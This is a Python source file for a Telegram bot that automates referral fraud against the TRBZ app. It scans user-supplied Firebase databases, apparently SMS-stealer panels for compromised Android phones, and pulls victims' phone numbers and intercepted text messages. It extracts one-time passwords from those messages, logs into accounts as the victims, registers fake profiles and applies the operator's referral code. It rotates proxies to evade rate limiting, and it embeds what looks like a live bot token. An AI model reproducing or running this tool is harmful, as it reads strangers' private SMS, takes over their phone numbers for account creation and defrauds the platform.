#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
TRBZ Auto-Referral Telegram Bot — Firebase Edition (v5 FINAL / LAUNCH)

================================================================================
FIXES IN v5 (from production log 22:56-23:09):
================================================================================
1. REFERRAL_ALREADY_APPLIED → fetch /users/me; if applied code == our ref,
   count as SUCCESS (referral already counted on TRBZ side).
   If different code → permanent fail (already_other).
2. 403 ForbiddenException "User not eligible" → permanent fail, no retries.
3. 429 Cloudflare 1015 → per-proxy 60s cooldown + rotate + retry.
   Phone is NOT marked failed on a rate limit.
4. TG connection reset → retry with backoff in tg().
5. Channel check → cached per-user (20s) + parallel getChatMember.
6. Engine start → proxy probe runs in background, poll loop never blocks.
================================================================================
"""

import os, re, json, time, random, sqlite3, threading, html, traceback
from datetime import datetime
from concurrent.futures import ThreadPoolExecutor, as_completed
from urllib.parse import quote, urljoin

import requests
import urllib3

urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)

# ───────────────────────────── CONFIG ─────────────────────────────
BOT_TOKEN = os.getenv("BOT_TOKEN", "9092532822:AAHe1xGIGIlbKGIGxWmWGDnIIoDlSkmXU6Q")
_ADMIN_RAW = os.getenv("ADMIN_ID", "8628739144")
ADMIN_ID = int(_ADMIN_RAW) if str(_ADMIN_RAW).isdigit() else 8628739144
_EXTRA = os.getenv("EXTRA_ADMINS", "")
EXTRA_ADMINS = {int(x) for x in _EXTRA.split(",") if x.strip().isdigit()}
ADMIN_IDS = ({ADMIN_ID} if ADMIN_ID else set()) | EXTRA_ADMINS

DB_PATH = "trbz_bot.db"
API_BASE = "https://api.trbz.in/prod/api"
API_HDR = {
    "Content-Type": "application/json",
    "Accept": "application/json",
    "Origin": "https://app.trbz.in",
    "Referer": "https://app.trbz.in/",
    "User-Agent": "Mozilla/5.0 (Linux; Android 13; SM-G991B) AppleWebKit/537.36 "
                  "(KHTML, like Gecko) Chrome/120.0.0.0 Mobile Safari/537.36",
}
REQUEST_TIMEOUT = 15
TG_API = f"https://api.telegram.org/bot{BOT_TOKEN}"
TG = requests.Session()
BOT_USERNAME = "trbzrefer_bot"

R = "\033[0m"; B1 = "\033[1m"; DIM = "\033[2m"
RED = "\033[91m"; GRN = "\033[92m"; YLW = "\033[93m"
BLU = "\033[94m"; MAG = "\033[95m"; CYN = "\033[96m"

# ───────────────────────────── DB ─────────────────────────────
DB_LOCK = threading.RLock()
CONN = sqlite3.connect(DB_PATH, check_same_thread=False, timeout=30.0)
CONN.row_factory = sqlite3.Row
CONN.execute("PRAGMA journal_mode=WAL")
CONN.execute("PRAGMA busy_timeout=15000")
CONN.execute("PRAGMA synchronous=NORMAL")
CONN.execute("PRAGMA cache_size=-8000")

def ts():
    return int(time.time())

def q(sql, args=()):
    with DB_LOCK:
        return CONN.execute(sql, args).fetchall()

def one(sql, args=()):
    with DB_LOCK:
        return CONN.execute(sql, args).fetchone()

def x(sql, args=()):
    with DB_LOCK:
        cur = CONN.execute(sql, args)
        CONN.commit()
        return cur.lastrowid

def init_db():
    with DB_LOCK:
        CONN.executescript("""
        CREATE TABLE IF NOT EXISTS users(
            id INTEGER PRIMARY KEY, username TEXT DEFAULT '', first_name TEXT DEFAULT '',
            joined_at INTEGER DEFAULT 0, last_seen INTEGER DEFAULT 0,
            referrer_id INTEGER DEFAULT 0, ref_credited INTEGER DEFAULT 0,
            referrals INTEGER DEFAULT 0, lifetime_referrals INTEGER DEFAULT 0,
            access_until INTEGER DEFAULT 0,
            banned INTEGER DEFAULT 0, verified_join INTEGER DEFAULT 0,
            notes TEXT DEFAULT '', trbz_ref TEXT DEFAULT '',
            own_ref_success INTEGER DEFAULT 0, own_ref_fail INTEGER DEFAULT 0,
            last_start INTEGER DEFAULT 0
        );
        CREATE TABLE IF NOT EXISTS admins(
            id INTEGER PRIMARY KEY, added_by INTEGER DEFAULT 0, added_at INTEGER DEFAULT 0
        );
        CREATE TABLE IF NOT EXISTS channels(
            id INTEGER PRIMARY KEY AUTOINCREMENT, chat_id TEXT UNIQUE,
            title TEXT DEFAULT '', link TEXT DEFAULT '',
            paused INTEGER DEFAULT 0, added_by INTEGER DEFAULT 0, added_at INTEGER DEFAULT 0
        );
        CREATE TABLE IF NOT EXISTS firebases(
            id INTEGER PRIMARY KEY AUTOINCREMENT, url TEXT UNIQUE,
            submitted_by INTEGER DEFAULT 0, added_at INTEGER DEFAULT 0,
            runs INTEGER DEFAULT 0, processed INTEGER DEFAULT 0, success INTEGER DEFAULT 0
        );
        CREATE TABLE IF NOT EXISTS proxies(
            id INTEGER PRIMARY KEY AUTOINCREMENT, url TEXT UNIQUE,
            owner_id INTEGER DEFAULT 0, added_at INTEGER DEFAULT 0,
            alive INTEGER DEFAULT 0, fails INTEGER DEFAULT 0
        );
        CREATE TABLE IF NOT EXISTS used_phones(
            phone TEXT PRIMARY KEY, ts INTEGER DEFAULT 0, user_id INTEGER DEFAULT 0,
            status TEXT DEFAULT '', ref_code TEXT DEFAULT '', attempts INTEGER DEFAULT 1,
            last_reason TEXT DEFAULT ''
        );
        CREATE TABLE IF NOT EXISTS settings(key TEXT PRIMARY KEY, value TEXT DEFAULT '');
        CREATE TABLE IF NOT EXISTS logs(
            id INTEGER PRIMARY KEY AUTOINCREMENT, ts INTEGER DEFAULT 0,
            level TEXT DEFAULT 'info', msg TEXT DEFAULT '', user_id INTEGER DEFAULT 0
        );
        CREATE TABLE IF NOT EXISTS referral_events(
            id INTEGER PRIMARY KEY AUTOINCREMENT, new_user INTEGER DEFAULT 0,
            referrer INTEGER DEFAULT 0, ts INTEGER DEFAULT 0,
            ref_code TEXT DEFAULT ''
        );
        CREATE TABLE IF NOT EXISTS job_history(
            id INTEGER PRIMARY KEY AUTOINCREMENT, user_id INTEGER DEFAULT 0,
            started INTEGER DEFAULT 0, finished INTEGER DEFAULT 0,
            fb_count INTEGER DEFAULT 0, total INTEGER DEFAULT 0,
            success INTEGER DEFAULT 0, failed INTEGER DEFAULT 0,
            skipped INTEGER DEFAULT 0, ref_code TEXT DEFAULT ''
        );
        CREATE TABLE IF NOT EXISTS otp_debug(
            id INTEGER PRIMARY KEY AUTOINCREMENT, ts INTEGER DEFAULT 0,
            phone TEXT DEFAULT '', body TEXT DEFAULT '', otp TEXT DEFAULT '',
            verify_status INTEGER DEFAULT 0, verify_body TEXT DEFAULT ''
        );
        """)
        migrations = [
            ("users", "trbz_ref", "ALTER TABLE users ADD COLUMN trbz_ref TEXT DEFAULT ''"),
            ("users", "own_ref_success", "ALTER TABLE users ADD COLUMN own_ref_success INTEGER DEFAULT 0"),
            ("users", "own_ref_fail", "ALTER TABLE users ADD COLUMN own_ref_fail INTEGER DEFAULT 0"),
            ("users", "lifetime_referrals", "ALTER TABLE users ADD COLUMN lifetime_referrals INTEGER DEFAULT 0"),
            ("users", "last_start", "ALTER TABLE users ADD COLUMN last_start INTEGER DEFAULT 0"),
            ("used_phones", "ref_code", "ALTER TABLE used_phones ADD COLUMN ref_code TEXT DEFAULT ''"),
            ("used_phones", "attempts", "ALTER TABLE used_phones ADD COLUMN attempts INTEGER DEFAULT 1"),
            ("used_phones", "last_reason", "ALTER TABLE used_phones ADD COLUMN last_reason TEXT DEFAULT ''"),
            ("referral_events", "ref_code", "ALTER TABLE referral_events ADD COLUMN ref_code TEXT DEFAULT ''"),
        ]
        for table, col, ddl in migrations:
            try:
                cols = [r["name"] for r in CONN.execute(f"PRAGMA table_info({table})")]
                if col not in cols:
                    CONN.execute(ddl)
            except Exception:
                pass
        try:
            CONN.execute("UPDATE users SET lifetime_referrals=referrals WHERE lifetime_referrals=0 AND referrals>0")
        except Exception:
            pass
        CONN.commit()

DEFAULT_SETTINGS = {
    "trbz_ref": "",
    "req_refs": "3",
    "access_hours": "1",
    "otp_timeout": "30",
    "workers": "2",
    "max_per_fb": "100",
    "jitter_min": "1.0",
    "jitter_max": "2.0",
    "require_proxy": "1",
    "maintenance": "0",
    "owner_contact": "@brutaldeu",
    "otp_debug": "0",
    "max_attempts": "3",
    "start_cooldown": "10",
    "min_proxies_user": "10",
}

def init_settings():
    for k, v in DEFAULT_SETTINGS.items():
        x("INSERT OR IGNORE INTO settings(key, value) VALUES(?,?)", (k, v))

def get_setting(k, d=""):
    r = one("SELECT value FROM settings WHERE key=?", (k,))
    return r["value"] if r else d

def set_setting(k, v):
    x("INSERT OR REPLACE INTO settings(key, value) VALUES(?,?)", (k, str(v)))

def get_int(k, d=0):
    try:
        return int(float(get_setting(k, str(d))))
    except Exception:
        return d

def get_float(k, d=0.0):
    try:
        return float(get_setting(k, str(d)))
    except Exception:
        return d

def log(level, msg, uid=0):
    msg = str(msg)[:1200]
    t = datetime.now().strftime("%H:%M:%S")
    col = GRN if level == "info" else (YLW if level == "warn" else RED)
    print(f"{DIM}{t}{R} {col}{level.upper():5}{R} {msg}", flush=True)
    try:
        x("INSERT INTO logs(ts, level, msg, user_id) VALUES(?,?,?,?)",
          (ts(), level, msg, uid))
    except Exception:
        pass

# ───────────────────────────── HELPERS ─────────────────────────────
def E(s):
    return html.escape(str(s), quote=False)

def short(s, n=34):
    s = str(s)
    return s if len(s) <= n else s[:n - 1] + "…"

def fmt_dur(sec):
    sec = int(max(0, sec))
    h, rem = divmod(sec, 3600)
    m, s = divmod(rem, 60)
    if h:
        return f"{h}h {m}m"
    if m:
        return f"{m}m {s}s"
    return f"{s}s"

def fmt_dt(t):
    try:
        return datetime.fromtimestamp(int(t)).strftime("%d %b %Y %H:%M")
    except Exception:
        return "-"

def mask_proxy(url):
    try:
        return re.sub(r"//[^@]+@", "//***@", url)
    except Exception:
        return url

# ───────────────────────────── TELEGRAM (retry on reset) ─────────────────────────────
def tg(method, **params):
    for attempt in range(3):
        try:
            r = TG.post(f"{TG_API}/{method}", json=params, timeout=60)
            js = r.json()
            if not js.get("ok"):
                desc = js.get("description", "")
                if "message is not modified" not in desc:
                    log("warn", f"TG {method}: {desc}")
                return None
            return js.get("result")
        except (requests.exceptions.ConnectionError,
                requests.exceptions.Timeout,
                requests.exceptions.ReadTimeout) as e:
            if attempt < 2:
                time.sleep(1.0 + attempt * 1.5)
                continue
            log("err", f"TG {method} exc: {e}")
            return None
        except Exception as e:
            log("err", f"TG {method} exc: {e}")
            return None

def send_message(chat_id, text, kb=None, disable_preview=True):
    params = {
        "chat_id": chat_id, "text": text[:4000],
        "parse_mode": "HTML", "disable_web_page_preview": disable_preview,
    }
    if kb:
        params["reply_markup"] = kb
    return tg("sendMessage", **params)

def edit_message(chat_id, message_id, text, kb=None):
    params = {
        "chat_id": chat_id, "message_id": message_id, "text": text[:4000],
        "parse_mode": "HTML", "disable_web_page_preview": True,
    }
    if kb:
        params["reply_markup"] = kb
    return tg("editMessageText", **params)

def answer_cb(cqid, text="", alert=False):
    try:
        TG.post(f"{TG_API}/answerCallbackQuery",
                json={"callback_query_id": cqid, "text": text[:190], "show_alert": alert},
                timeout=20)
    except Exception:
        pass

def tg_doc(chat_id, filename, data_bytes, caption=""):
    try:
        r = requests.post(
            f"{TG_API}/sendDocument",
            data={"chat_id": chat_id, "caption": caption[:900]},
            files={"document": (filename, data_bytes, "application/json")},
            timeout=120,
        )
        return r.json().get("ok", False)
    except Exception as e:
        log("err", f"sendDocument: {e}")
        return False

def K(rows):
    return {"inline_keyboard": rows}

def B(text, data):
    return {"text": text, "callback_data": data}

def U(text, url):
    return {"text": text, "url": url}

# ───────────────────────────── PROXY COOLDOWN ─────────────────────────────
PROXY_COOL = {}
PROXY_COOL_LOCK = threading.Lock()

def proxy_is_cooled(url):
    if not url:
        return False
    with PROXY_COOL_LOCK:
        return PROXY_COOL.get(url, 0) > time.time()

def cool_proxy(url, secs=60):
    if not url:
        return
    with PROXY_COOL_LOCK:
        PROXY_COOL[url] = time.time() + secs

# ───────────────────────────── PROXIES ─────────────────────────────
def normalize_proxy(raw):
    s = (raw or "").strip()
    if not s:
        return None
    if s.startswith(("http://", "https://")):
        return s
    if "@" in s or ":" in s:
        return "http://" + s
    return None

def probe_proxy(url):
    try:
        r = requests.get("https://api.ipify.org",
                         proxies={"http": url, "https": url},
                         timeout=10, verify=False)
        if r.status_code == 200 and re.match(r"^\d+\.\d+\.\d+\.\d+$", r.text.strip()):
            return True
    except Exception:
        pass
    return False

class ProxyManager:
    def __init__(self):
        self.lock = threading.Lock()
        self.rows = []
        self.idx = 0
        self.reload()

    def reload(self):
        rows = [dict(r) for r in q("SELECT url, owner_id FROM proxies WHERE alive=1")]
        with self.lock:
            self.rows = rows

    def get(self, prefer_owner=None):
        """Return an uncooled proxy (owned by prefer_owner if possible).
        If all cooled, return least-cooled so we still attempt."""
        with self.lock:
            pool = self.rows
            if not pool:
                return None
            if prefer_owner:
                sub = [r for r in pool if r["owner_id"] == prefer_owner]
                if sub:
                    pool = sub
            now = time.time()
            avail = []
            for r in pool:
                with PROXY_COOL_LOCK:
                    until = PROXY_COOL.get(r["url"], 0)
                if until <= now:
                    avail.append(r)
            if not avail:
                # all cooled — return least cooled
                sorted_pool = sorted(pool, key=lambda r: PROXY_COOL.get(r["url"], 0))
                return sorted_pool[0]["url"]
            p = avail[self.idx % len(avail)]["url"]
            self.idx += 1
            return p

    def alive_count(self, owner=None):
        with self.lock:
            if owner is None:
                return len(self.rows)
            return len([r for r in self.rows if r["owner_id"] == owner])

    def report_fail(self, url):
        if not url:
            return
        try:
            x("UPDATE proxies SET fails=fails+1 WHERE url=?", (url,))
            r = one("SELECT fails FROM proxies WHERE url=?", (url,))
            if r and r["fails"] >= 10:
                x("UPDATE proxies SET alive=0 WHERE url=?", (url,))
                with self.lock:
                    self.rows = [z for z in self.rows if z["url"] != url]
        except Exception:
            pass

PM = None

def refresh_proxies_startup():
    urls = [r["url"] for r in q("SELECT url FROM proxies")]
    if not urls:
        return
    log("info", f"startup proxy probe: {len(urls)} proxies")
    with ThreadPoolExecutor(max_workers=10) as ex:
        res = list(ex.map(lambda u: (u, probe_proxy(u)), urls))
    alive = 0
    for u, a in res:
        x("UPDATE proxies SET alive=? WHERE url=?", (1 if a else 0, u))
        if a:
            alive += 1
    PM.reload()
    log("info", f"startup proxy probe done: {alive}/{len(urls)} alive")

# ───────────────────────────── TRBZ API ─────────────────────────────
def deep_find(obj, keys):
    if isinstance(obj, dict):
        for k, v in obj.items():
            if k in keys and isinstance(v, (str, int)) and str(v).strip():
                return str(v)
        for v in obj.values():
            r = deep_find(v, keys)
            if r:
                return r
    elif isinstance(obj, list):
        for v in obj:
            r = deep_find(v, keys)
            if r:
                return r
    return None

def js_has_error(js):
    if not isinstance(js, dict):
        return False
    if js.get("success") is False:
        return True
    err = js.get("error")
    if err not in (None, False, "", 0, "false"):
        return True
    sc = js.get("statusCode")
    if isinstance(sc, int) and sc >= 400:
        return True
    d = js.get("data")
    if isinstance(d, dict):
        if d.get("success") is False:
            return True
        derr = d.get("error")
        if derr not in (None, False, "", 0, "false"):
            return True
    return False

def _raw_request(session, method, url, hdr, body):
    r = None
    for _ in range(3):
        try:
            r = session.request(method, url, json=body, headers=hdr,
                                timeout=REQUEST_TIMEOUT, allow_redirects=False)
        except Exception:
            raise
        if r.status_code in (301, 302, 303, 307, 308):
            loc = r.headers.get("Location")
            if not loc:
                return r
            url = urljoin(url, loc)
            if r.status_code == 303:
                method = "GET"
                body = None
            continue
        return r
    return r

def _candidate_paths(path):
    p = path
    if p.startswith("/auth/") and not p.endswith("/"):
        p = p + "/"
    out = [p]
    alt = p[:-1] if p.endswith("/") else p + "/"
    if alt != p:
        out.append(alt)
    return out

def trbz_call(method, path, body=None, token=None, prefer_owner=None, retries=4):
    last = (0, {"_err": "none"})
    candidates = _candidate_paths(path)

    for attempt in range(retries):
        proxy = PM.get(prefer_owner) if PM else None
        s = requests.Session()
        s.verify = False
        if proxy:
            s.proxies = {"http": proxy, "https": proxy}
        hdr = dict(API_HDR)
        if token:
            hdr["Authorization"] = "Bearer " + token

        got_response = False
        for cand in candidates:
            url = API_BASE + cand
            try:
                r = _raw_request(s, method, url, hdr, body)
            except Exception as e:
                last = (0, {"_err": str(e)[:140]})
                continue

            try:
                js = r.json()
            except Exception:
                js = {"_raw": r.text[:300]}
            st = r.status_code
            last = (st, js)
            got_response = True

            if st in (404, 405) and cand != candidates[-1]:
                continue

            if st == 429:
                if proxy:
                    cool_proxy(proxy, 60)
                    if PM:
                        PM.report_fail(proxy)
                time.sleep(2.0 + attempt * 0.8)
                break
            if st in (403, 502, 503, 504):
                if proxy and PM:
                    PM.report_fail(proxy)
                time.sleep(1.0 + attempt * 0.6)
                break
            return st, js

        if not got_response:
            if proxy and PM:
                PM.report_fail(proxy)
            time.sleep(1.0 + attempt * 0.5)

    return last

# ───────────────────────────── AUTH ─────────────────────────────
FIRST_NAMES = ["Rohit", "Aman", "Karan", "Aditya", "Nikhil", "Sahil", "Rahul", "Vikas",
               "Priya", "Sneha", "Ananya", "Neha", "Pooja", "Riya", "Aarav", "Ishaan",
               "Arjun", "Dev", "Manish", "Sagar", "Kunal", "Tanmay", "Yash", "Harsh",
               "Shreya", "Kavya", "Meera", "Nisha", "Ritika", "Simran"]
LAST_NAMES = ["Verma", "Sharma", "Patel", "Kulkarni", "Joshi", "Singh", "Gupta", "Mehta",
              "Shah", "Iyer", "Nair", "Reddy", "Das", "Khan", "Yadav", "Chavan", "Pawar"]
INTEREST_SETS = [[1, 3, 6], [2, 5, 9], [8, 11, 13], [4, 7, 12], [1, 8, 14]]

def build_profile():
    first = random.choice(FIRST_NAMES)
    last = random.choice(LAST_NAMES)
    rnd = random.randint(100, 9999)
    dob = f"{random.randint(2001, 2005)}-{random.randint(1, 12):02d}-{random.randint(1, 28):02d}"
    return {
        "fullName": f"{first} {last}",
        "email": f"{first.lower()}.{last.lower()}{rnd}@gmail.com",
        "gender": random.choice(["MALE", "FEMALE"]),
        "dateOfBirth": dob,
        "state_id": 6,
        "city_id": 68,
        "college_id": 1707,
        "othersCollegeName": "Others",
        "interestIds": random.choice(INTEREST_SETS),
    }

def request_otp_api(phone):
    """
    429 (Cloudflare 1015) = rate limit, NOT a phone failure.
    Retry with proxy rotation; wait longer between outer rounds.
    """
    body = {"countryCode": "+91", "mobileNumber": phone}
    st, js = 0, {}
    for outer in range(2):
        st, js = trbz_call("POST", "/auth/request-otp", body, retries=4)
        if st in (200, 201) and not js_has_error(js):
            return True, st, js
        if st == 429:
            time.sleep(15 + outer * 10)
            continue
        return False, st, js
    return False, st, js

def verify_otp_api(phone, candidates):
    """Try ALL candidate OTPs in score order. First 200+token wins."""
    last_st, last_js = 0, {}
    for otp in candidates:
        body = {"mobileNumber": phone, "otpCode": otp}
        st, js = trbz_call("POST", "/auth/verify-otp", body)
        last_st, last_js = st, js
        if st in (200, 201):
            token = deep_find(js, ("accessToken", "token", "access_token"))
            if token and not js_has_error(js):
                if get_setting("otp_debug", "0") == "1":
                    log("info", f"verify OK +91{phone} otp={otp}")
                return st, js, token
            if get_setting("otp_debug", "0") == "1":
                log("warn", f"verify 200 no token +91{phone} otp={otp}: {str(js)[:200]}")
            continue
        if st == 401:
            continue
        break
    if get_setting("otp_debug", "0") == "1":
        log("warn", f"verify failed all candidates +91{phone} cands={candidates} ({last_st}) {str(last_js)[:200]}")
    return last_st, last_js, None

def register_user(token):
    """
    already-registered = OK (account exists → continue to apply).
    Only ONE body (whitelist rejects extra fields).
    """
    body = build_profile()
    st, js = trbz_call("POST", "/users/register", body, token=token)
    if st in (200, 201, 409):
        val = None
        if isinstance(js, dict):
            val = js.get("is_eligible")
            if val is None and isinstance(js.get("data"), dict):
                val = js["data"].get("is_eligible")
        if val is False:
            reason = ""
            if isinstance(js, dict):
                reason = js.get("waitlist_reason") or ""
                if not reason and isinstance(js.get("data"), dict):
                    reason = js["data"].get("waitlist_reason") or ""
            log("warn", f"register not eligible: {reason}")
            return st, js, False
        return st, js, True
    if st == 400:
        txt = str(js).lower()
        if "already registered" in txt or "cannot be changed" in txt:
            log("info", "register: already registered — proceeding to apply")
            return st, js, True
    log("warn", f"register {st}: {str(js)[:200]}")
    return st, js, False

def fetch_me(token):
    for ep in ("/users/me", "/users/profile", "/referrals/me", "/referrals"):
        st, js = trbz_call("GET", ep, token=token)
        if st == 200:
            return js
    return None

def check_me_ref(token, ref):
    """
    Look at /users/me for the applied referral code.
    Returns (matches: bool|None, raw).
    """
    me = fetch_me(token)
    if not me:
        return None, None
    ref_u = ref.upper()
    for k in ("appliedReferralCode", "referralCode", "referredByCode",
              "referral_code", "referredBy", "appliedBy",
              "invitedBy", "referrerCode", "usedReferralCode"):
        v = deep_find(me, (k,))
        if v and str(v).upper() == ref_u:
            return True, me
    # secondary: see if referral field mentions the code
    try:
        txt = json.dumps(me)
        if ref_u in txt.upper() and "referral" in txt.lower():
            return True, me
    except Exception:
        pass
    return False, me

def apply_referral_api(token, ref):
    """
    Returns (status, js, status_str) where status_str is one of:
      success | already_matched | already_other | not_eligible | auth_fail | fail
    """
    if not ref:
        return 0, {}, "no_code"
    attempts = [
        ("/referrals/apply", {"code": ref}),
        ("/referrals/apply/", {"code": ref}),
        ("/referrals/claim", {"code": ref}),
    ]
    last_st, last_js = 0, {}
    for ep, body in attempts:
        st, js = trbz_call("POST", ep, body, token=token)
        last_st, last_js = st, js
        if st in (200, 201) and not js_has_error(js):
            me = fetch_me(token)
            if get_setting("otp_debug", "0") == "1" and me:
                log("info", f"after apply /users/me: {str(me)[:280]}")
            return st, js, "success"
        if st in (400, 409, 422):
            txt = str(js).lower()
            if "already" in txt or "applied" in txt or "referral_already" in txt:
                matches, me = check_me_ref(token, ref)
                if matches is True:
                    log("info", f"already applied — code matches ours ({ref})")
                    return st, js, "already_matched"
                log("warn", f"already applied — different code ({ref})")
                return st, js, "already_other"
            continue
        if st == 403:
            txt = str(js).lower()
            if "not eligible" in txt or "ineligible" in txt or "forbidden" in txt:
                return st, js, "not_eligible"
            return st, js, "fail"
        if st in (404, 405):
            continue
        if st in (401,):
            return st, js, "auth_fail"
    return last_st, last_js, "fail"

# ───────────────────────────── FIREBASE ─────────────────────────────
ROOT_KEYS = ["clients", "devices", "users", "Clients", "Devices",
             "client", "device", "phones", "mobiles", "sessions",
             "data", "panel", "root", "app"]
SMS_SUBPATHS = ["messages", "sms", "inbox", "Sms", "SMS", "callLogs",
                "calls", "notifications", "receivedSms", "smsList",
                "message", "Messages", "texts", "chats", "otp", "otps"]
ONLINE_FIELDS = ("status", "online", "isOnline", "connected", "active")
ONLINE_TRUE = {"true", "1", "online", "connected", "active", "yes"}
PHONE_PATTERNS = [
    (re.compile(r'(?:phone|mobile|number|mob|no)[\s:]*(?:\+?91[\s-]?)?([6-9]\d{9})', re.I), 15),
    (re.compile(r'\b(?:\+91|91)?([6-9]\d{9})\b'), 10),
    (re.compile(r'[^0-9]([6-9]\d{9})[^0-9]'), 5),
]

def norm_fb(url):
    s = (url or "").strip()
    if not s:
        return None
    if not s.startswith("http"):
        s = "https://" + s
    s = re.sub(r"^(https?://[^/]+).*$", r"\1", s)
    s = s.rstrip("/")
    if "firebaseio.com" not in s and "firebasedatabase.app" not in s:
        return None
    return s + "/"

def _is_online(dev):
    for field in ONLINE_FIELDS:
        raw = dev.get(field)
        if raw is None:
            continue
        if isinstance(raw, bool):
            return raw
        if isinstance(raw, int):
            return raw == 1
        if str(raw).lower().strip() in ONLINE_TRUE:
            return True
    return False

def _clean_phone(raw):
    if not raw:
        return None
    d = re.sub(r"\D", "", str(raw))
    if d.startswith("91") and len(d) == 12:
        d = d[2:]
    if d.startswith("0") and len(d) == 11:
        d = d[1:]
    if len(d) == 10 and d[0] in "6789":
        return d
    return None

def _phone_from_device_fields(dev):
    sims = dev.get("sims", [])
    if isinstance(sims, dict):
        sims = list(sims.values())
    if isinstance(sims, list):
        for sim in sims[:2]:
            if isinstance(sim, dict):
                for k in ("phoneNumber", "phone", "number", "mobNo", "mob"):
                    p = _clean_phone(sim.get(k))
                    if p:
                        return p
    for k in ("mobNo", "mob", "phoneNumber", "phone", "number", "mobile"):
        p = _clean_phone(dev.get(k))
        if p:
            return p
    return None

def _phone_from_messages_data(data):
    from collections import Counter
    counts = Counter()
    items = data.values() if isinstance(data, dict) else (data if isinstance(data, list) else [])
    for msg in items:
        if not isinstance(msg, dict):
            continue
        text = str(msg.get("body") or msg.get("message") or msg.get("text")
                   or msg.get("content") or "")
        for pat, score in PHONE_PATTERNS:
            for num in pat.findall(text):
                d = re.sub(r"\D", "", num)
                if d.startswith("91") and len(d) == 12:
                    d = d[2:]
                if len(d) == 10 and d[0] in "6789":
                    counts[d] += score
    return counts.most_common(1)[0][0] if counts else None

def _fetch_msgs_phone(fb_url, cid):
    s = requests.Session()
    s.verify = False
    for sub in ("messages", "sms", "SMS", "inbox"):
        try:
            r = s.get(f"{fb_url}{sub}/{cid}.json", timeout=8)
            if r.status_code == 200:
                data = r.json()
                if data:
                    p = _phone_from_messages_data(data)
                    if p:
                        return p
        except Exception:
            continue
    return None

def _devices_from_raw(raw, fb_url, ev):
    if not isinstance(raw, dict) or not raw:
        return []
    online, offline = {}, {}
    for cid, dev in raw.items():
        if not isinstance(dev, dict):
            continue
        if _is_online(dev):
            online[cid] = dev
        else:
            offline[cid] = dev
    pool = online if online else offline
    if not pool:
        return []

    def worker(item):
        cid, dev = item
        p = _phone_from_device_fields(dev) or _fetch_msgs_phone(fb_url, cid)
        return (cid, p) if p else None

    result = []
    seen = set()
    with ThreadPoolExecutor(max_workers=40) as ex:
        futs = [ex.submit(worker, it) for it in pool.items()]
        for f in as_completed(futs):
            if ev.is_set():
                break
            try:
                r = f.result()
            except Exception:
                r = None
            if r and r[1] not in seen:
                seen.add(r[1])
                result.append({"cid": r[0], "phone": r[1]})
    return result

def extract_devices(fb_url, ev):
    s = requests.Session()
    s.verify = False
    for key in ROOT_KEYS:
        if ev.is_set():
            return []
        try:
            r = s.get(f"{fb_url}{key}.json", timeout=12)
            if r.status_code == 200:
                data = r.json()
                if isinstance(data, dict) and data:
                    devs = _devices_from_raw(data, fb_url, ev)
                    if devs:
                        log("info", f"root /{key}.json → {len(devs)} devices")
                        return devs
        except Exception:
            continue
    try:
        r = s.get(f"{fb_url}.json?shallow=true", timeout=12)
        shallow = r.json()
        if isinstance(shallow, dict):
            for key in list(shallow.keys()):
                if ev.is_set():
                    return []
                if key in ROOT_KEYS:
                    continue
                try:
                    r2 = s.get(f"{fb_url}{key}.json", timeout=12)
                    data = r2.json()
                    if isinstance(data, dict) and data:
                        devs = _devices_from_raw(data, fb_url, ev)
                        if devs:
                            log("info", f"shallow /{key}.json → {len(devs)} devices")
                            return devs
                except Exception:
                    continue
    except Exception:
        pass
    return []

def get_last_key(fb_url, cid):
    latest = None
    active_sub = None
    s = requests.Session()
    s.verify = False
    for sub in SMS_SUBPATHS:
        try:
            url = f'{fb_url}{sub}/{cid}.json?orderBy="$key"&limitToLast=1'
            r = s.get(url, timeout=4)
            if r.status_code != 200:
                continue
            data = r.json()
            if isinstance(data, dict) and data:
                key = sorted(data.keys())[-1]
                if latest is None or key > latest:
                    latest = key
                    active_sub = sub
        except Exception:
            continue
    return latest, active_sub

def extract_otp_candidates(body):
    from collections import defaultdict
    if not body:
        return []
    low = body.lower()
    cands = re.findall(r"\b(\d{4,6})\b", body)
    if not cands:
        return []
    scores = defaultdict(int)
    is_trbz = "trbz" in low
    has_otp_word = any(kw in low for kw in (
        "otp", "code", "verify", "verification", "pin", "one time",
        "passcode", "password", "secret"))
    for c in cands:
        n = int(c)
        if 1900 <= n <= 2099:
            continue
        scores[c] += 1
        if is_trbz:
            scores[c] += 12
        if has_otp_word:
            scores[c] += 5
        if len(c) == 6:
            scores[c] += 6
        elif len(c) == 5:
            scores[c] += 2
        if re.search(rf"[₹Rs\.]\s*{re.escape(c)}", body):
            scores[c] -= 20
        if re.search(rf"₹\s*{re.escape(c)}\b", body):
            scores[c] -= 20
    if not scores:
        return []
    ordered = sorted(scores.keys(), key=lambda k: scores[k], reverse=True)
    return ordered[:4]

def _msg_body(msg):
    if isinstance(msg, str):
        return msg
    if not isinstance(msg, dict):
        return ""
    for k in ("otp", "code", "otpCode"):
        v = msg.get(k)
        if v is not None and re.fullmatch(r"\d{4,6}", str(v).strip()):
            return f"otp {v}"
    parts = []
    for k in ("body", "message", "text", "content", "msg"):
        v = msg.get(k)
        if isinstance(v, str) and v:
            parts.append(v)
    if not parts:
        for v in msg.values():
            if isinstance(v, str):
                parts.append(v)
    return " ".join(parts)

def wait_for_otp(fb_url, cid, last_key, active_sub, timeout, ev, phone=""):
    deadline = time.time() + timeout
    s = requests.Session()
    s.verify = False
    paths = SMS_SUBPATHS
    if active_sub and active_sub in SMS_SUBPATHS:
        paths = [active_sub] + [p for p in SMS_SUBPATHS if p != active_sub]
    while time.time() < deadline:
        if ev.is_set():
            return [], ""
        for sub in paths:
            try:
                url = f'{fb_url}{sub}/{cid}.json?orderBy="$key"&limitToLast=20'
                r = s.get(url, timeout=4)
                if r.status_code != 200:
                    continue
                msgs = r.json()
                if not isinstance(msgs, dict):
                    continue
                for key in sorted(msgs.keys(), reverse=True):
                    if last_key and key <= last_key:
                        break
                    body = _msg_body(msgs[key])
                    if not body:
                        continue
                    cands = extract_otp_candidates(body)
                    if cands:
                        if get_setting("otp_debug", "0") == "1":
                            log("info", f"OTP candidates +91{phone}: {cands} from: {body[:180]}")
                            try:
                                x("INSERT INTO otp_debug(ts, phone, body, otp) VALUES(?,?,?,?)",
                                  (ts(), phone, body[:500], ",".join(cands)))
                            except Exception:
                                pass
                        return cands, body
            except Exception:
                continue
        time.sleep(1.0)
    return [], ""

# ───────────────────────────── STATE / PHONES ─────────────────────────────
STATE = {}
STATE_LOCK = threading.Lock()
JOBS = {}
JOBS_LOCK = threading.Lock()
